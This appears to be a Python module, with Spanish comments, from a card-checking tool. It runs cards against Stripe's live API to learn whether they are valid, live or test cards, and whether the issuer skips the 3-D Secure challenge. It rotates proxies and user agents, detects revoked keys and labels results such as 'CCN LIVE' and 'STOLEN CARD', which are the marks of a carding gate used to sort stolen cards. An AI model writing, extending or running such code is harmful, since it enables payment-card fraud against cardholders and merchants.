"""Gate de Stripe 3-D Secure 2.

Reproduce el arranque del flujo 3DS2 de Stripe contra una cuenta live:

    1. POST /v1/payment_methods     -> pm_   (valida PAN, marca, país, funding)
    2. POST /v1/confirmation_tokens -> ctoken_ (token de un solo uso)
    3. POST /v1/payment_intents     -> intent con `next_action` (requiere sk_)

El paso 3 es el que produce el `payatt_` que consume el ACS:

    POST https://hooks.stripe.com/3d_secure_2/fingerprint/{acct}/{payatt}

Ese endpoint **no emite veredicto**: devuelve un trampoline que hace
`postMessage({"source": "payatt_..."})` al padre, y el SDK de Stripe es quien
cierra el challenge. Se comprobó que acepta cualquier `payatt_` y cualquier
`acct_`, así que por sí solo no distingue una tarjeta viva de una inventada.

Por eso el gate es de dos niveles, igual que el de MercadoPago:

- `tokenize` (por defecto, gratis): pasos 1 y 2. Informa marca, país, tipo de
  tarjeta, si el BIN soporta 3DS según Stripe y los errores de validación
  (`incorrect_number`, `expired_card`, `invalid_expiry`, …).
- `3ds` (con `secret_key` en el perfil): añade el paso 3 y reporta el `payatt_`
  y el estado del intent, que es lo único que dice si el emisor pidió reto o
  pasó frictionless.

El importe se ancla al mínimo que acepta Stripe por moneda (`MINIMOS`): por
debajo responde 400 `amount_too_small` antes de mirar la tarjeta, y por arriba
solo sube la comisión sin cambiar el veredicto. Se toma de `extra.amount` en
unidades menores y `extra.currency`, con `1000` / `mxn` por defecto.

Con una `pk_live` el paso 3 responde 403 `secret_key_required`, así que el nivel
`3ds` no se puede simular desde aquí.
"""

from __future__ import annotations

import json
from typing import TYPE_CHECKING

import httpx

from ..useragents import random_ua

if TYPE_CHECKING:
    from ..cardcheck import CardData

API = "https://api.stripe.com/v1"
PM_URL = f"{API}/payment_methods"
CT_URL = f"{API}/confirmation_tokens"
PI_URL = f"{API}/payment_intents"

# El `payatt_` vive dentro de next_action.use_stripe_sdk en la respuesta del
# PaymentIntent; el fingerprint lo consume desde hooks.stripe.com.
FINGERPRINT = "https://hooks.stripe.com/3d_secure_2/fingerprint"

# Mínimo que acepta Stripe por moneda (en unidades menores: centavos). Por debajo
# responde 400 `amount_too_small` antes de mirar la tarjeta, así que el cobro se
# ancla aquí: subir el monto no cambia el veredicto, solo la comisión.
MINIMOS: dict[str, int] = {
    "mxn": 1000,  # 10.00 MXN
    "usd": 50,  # 0.50 USD
    "eur": 50,
    "gbp": 30,
    "cad": 50,
    "brl": 50,
}
MONEDA_POR_DEFECTO = "mxn"
MONTO_POR_DEFECTO = 1000

# Status del PaymentIntent que implican que el emisor no pidió reto.
SIN_RETO = frozenset({"succeeded", "processing", "canceled"})

ERROR_RULES: tuple[tuple[str, str, str], ...] = (
    ("incorrect_number", "danger", "INCORRECT NUMBER"),
    ("invalid_number", "danger", "INCORRECT NUMBER"),
    ("expired_card", "danger", "CARD EXPIRED"),
    ("invalid_expiry_year", "danger", "BAD EXPIRY"),
    ("invalid_expiry_month", "danger", "BAD EXPIRY"),
    ("incorrect_cvc", "info", "CCN LIVE · BAD CVV"),
    ("invalid_cvc", "danger", "BAD CVV FORMAT"),
    # Los codigos especificos van antes del generico: Stripe manda
    # `code: card_declined` junto a `decline_code: live_mode_test_card`, y sin
    # esta linea el cajon generico tapaba la tarjeta de prueba.
    ("live_mode_test_card", "info", "TARJETA DE PRUEBA EN MODO LIVE"),
    ("card_declined", "danger", "CARD DECLINED"),
    ("generic_decline", "danger", "GENERIC DECLINE"),
    ("do_not_honor", "danger", "DO NOT HONOR"),
    ("insufficient_funds", "info", "INSUFFICIENT FUNDS"),
    ("stolen_card", "info", "STOLEN CARD"),
    ("lost_card", "info", "LOST CARD"),
    ("pickup_card", "info", "PICKUP CARD"),
    ("card_not_supported", "danger", "PURCHASE NOT SUPPORTED"),
    ("transaction_not_allowed", "danger", "PURCHASE NOT SUPPORTED"),
    ("secret_key_required", "info", "NIVEL 3DS SIN sk_"),
    ("processing_error", "danger", "PROCESSING ERROR"),
)


def _headers(cabeceras: str = "") -> dict[str, str]:
    datos = {
        "accept": "application/json",
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": random_ua(),
    }
    if cabeceras:
        datos["stripe-version"] = cabeceras
    return datos


async def _post(
    client: httpx.AsyncClient,
    url: str,
    *,
    usuario: str,
    datos: dict[str, str],
) -> tuple[str, int]:
    """POST form-encoded con la clave como Basic; nunca sigue redirecciones."""
    respuesta = await client.post(
        url,
        auth=(usuario, ""),
        data=datos,
        headers=_headers(),
    )
    return respuesta.text, respuesta.status_code


def _campo(payload: dict, *ruta: str):
    actual = payload
    for clave in ruta:
        if not isinstance(actual, dict):
            return None
        actual = actual.get(clave)
    return actual


def _monto(target) -> tuple[int, str]:
    """(importe en unidades menores, moneda) anclado al mínimo de Stripe."""
    extra = target.extra or {}
    moneda = str(extra.get("currency") or MONEDA_POR_DEFECTO).lower()
    piso = MINIMOS.get(moneda, MONTO_POR_DEFECTO)
    try:
        pedido = int(float(extra.get("amount") or 0))
    except (TypeError, ValueError):
        pedido = 0
    return max(pedido, piso), moneda


def _resumen(payload: dict, pm: str, ctoken: str) -> str:
    """JSON propio con lo que el veredicto necesita, más chico que el de Stripe."""
    tarjeta = payload.get("card") or {}
    resumen = {
        "stage": "intent",
        "pm": pm,
        "ctoken": ctoken,
        "brand": tarjeta.get("brand"),
        "country": tarjeta.get("country"),
        "funding": tarjeta.get("funding"),
        "three_d_secure": _campo(tarjeta, "three_d_secure_usage", "supported"),
        "checks": tarjeta.get("checks") or {},
        "payatt": "",
        "intent_status": "",
    }
    return json.dumps(resumen, ensure_ascii=False)


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "tokenize",
) -> tuple[str, int]:
    """Devuelve (json propio, status). status 0 si la red falló."""

    proxy_url = proxy.random() if proxy else None
    extra = target.extra or {}
    secreta = str(extra.get("secret_key") or "")
    nombre = f"{ident.get('firstname', '')} {ident.get('lastname', '')}".strip()

    cuerpo_pm = {
        "type": "card",
        "card[number]": card.number,
        "card[exp_month]": card.month,
        "card[exp_year]": card.year,
        "card[cvc]": card.cvc,
        "billing_details[name]": nombre or "TITULAR PRUEBA",
        "billing_details[address][country]": "MX",
    }

    async with httpx.AsyncClient(
        timeout=timeout, proxy=proxy_url, follow_redirects=False
    ) as client:
        crudo, status = await _post(client, PM_URL, usuario=key, datos=cuerpo_pm)
        if status >= 400:
            return crudo, status

        pm = ""
        try:
            pm = str(json.loads(crudo).get("id") or "")
        except ValueError:
            return crudo, status
        if not pm:
            return crudo, status

        crudo_ct, status_ct = await _post(
            client, CT_URL, usuario=key, datos={"payment_method": pm}
        )
        ctoken = ""
        if status_ct < 400:
            try:
                ctoken = str(json.loads(crudo_ct).get("id") or "")
            except ValueError:
                ctoken = ""

        # El nivel por defecto del gate: sin cobro ni intent.
        if level != "3ds" or not secreta:
            resumen = _resumen(json.loads(crudo), pm, ctoken)
            if level == "3ds" and not secreta:
                resumen = json.loads(resumen)
                resumen["stage"] = "sin_sk"
                return json.dumps(resumen, ensure_ascii=False), status_ct
            return resumen, status_ct

        importe, moneda = _monto(target)
        datos_pi = {
            "amount": str(importe),
            "currency": moneda,
            "payment_method": pm,
            "confirm": "true",
            "payment_method_options[card][request_three_d_secure]": "any",
            "return_url": str(extra.get("return_url") or "https://cinemex.com/"),
        }
        crudo_pi, status_pi = await _post(client, PI_URL, usuario=secreta, datos=datos_pi)
        try:
            intent = json.loads(crudo_pi)
        except ValueError:
            return crudo_pi, status_pi

        if status_pi >= 400:
            return crudo_pi, status_pi

        resumen = json.loads(_resumen(intent, pm, ctoken))
        resumen["intent_status"] = str(intent.get("status") or "")
        resumen["amount"] = intent.get("amount")
        resumen["currency"] = intent.get("currency")
        payatt = _campo(
            intent, "next_action", "use_stripe_sdk", "three_d_secure_2_source"
        )
        if not payatt:
            payatt = _campo(intent, "next_action", "use_stripe_sdk", "source")
        resumen["payatt"] = str(payatt or "")
        return json.dumps(resumen, ensure_ascii=False), status_pi


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    """Traduce la respuesta a (kind, etiqueta)."""
    if status == 0:
        return "danger", "NETWORK ERROR"
    if status == 401:
        return "dead", "CLAVE REVOCADA"

    texto = (raw or "").lower()
    for aguja, kind, etiqueta in ERROR_RULES:
        if aguja in texto:
            return kind, etiqueta

    try:
        payload = json.loads(raw)
    except ValueError:
        return "unknown", "UNKNOWN ERROR"
    if not isinstance(payload, dict):
        return "unknown", "UNKNOWN ERROR"

    etapa = payload.get("stage")
    if etapa == "sin_sk":
        tres = bool(payload.get("three_d_secure"))
        return "info", "SIN sk_ · 3DS " + ("SOPORTADO" if tres else "NO SOPORTADO")

    estado = str(payload.get("intent_status") or "")
    if estado:
        if estado in SIN_RETO:
            return "success", "FRICTIONLESS · SIN RETO 3DS"
        if estado == "requires_action":
            if payload.get("payatt"):
                return "info", "RETO 3DS PENDIENTE"
            return "danger", "3DS SIN PAYATT"
        if estado == "requires_payment_method":
            return "danger", "CARD DECLINED"
        return "info", f"INTENT {estado.upper()}"

    if payload.get("pm"):
        tres = bool(payload.get("three_d_secure"))
        return "info", "TOKENIZADA · 3DS " + ("SOPORTADO" if tres else "NO SOPORTADO")

    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    if status == 401:
        return True
    bajo = (raw or "").lower()
    return any(
        marca in bajo
        for marca in ("api_key_expired", "api key expired", "incorrect api key")
    )


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


__all__ = [
    "ERROR_RULES",
    "FINGERPRINT",
    "attempt",
    "is_dead",
    "is_rate_limited",
    "should_retry",
    "verdict",
]
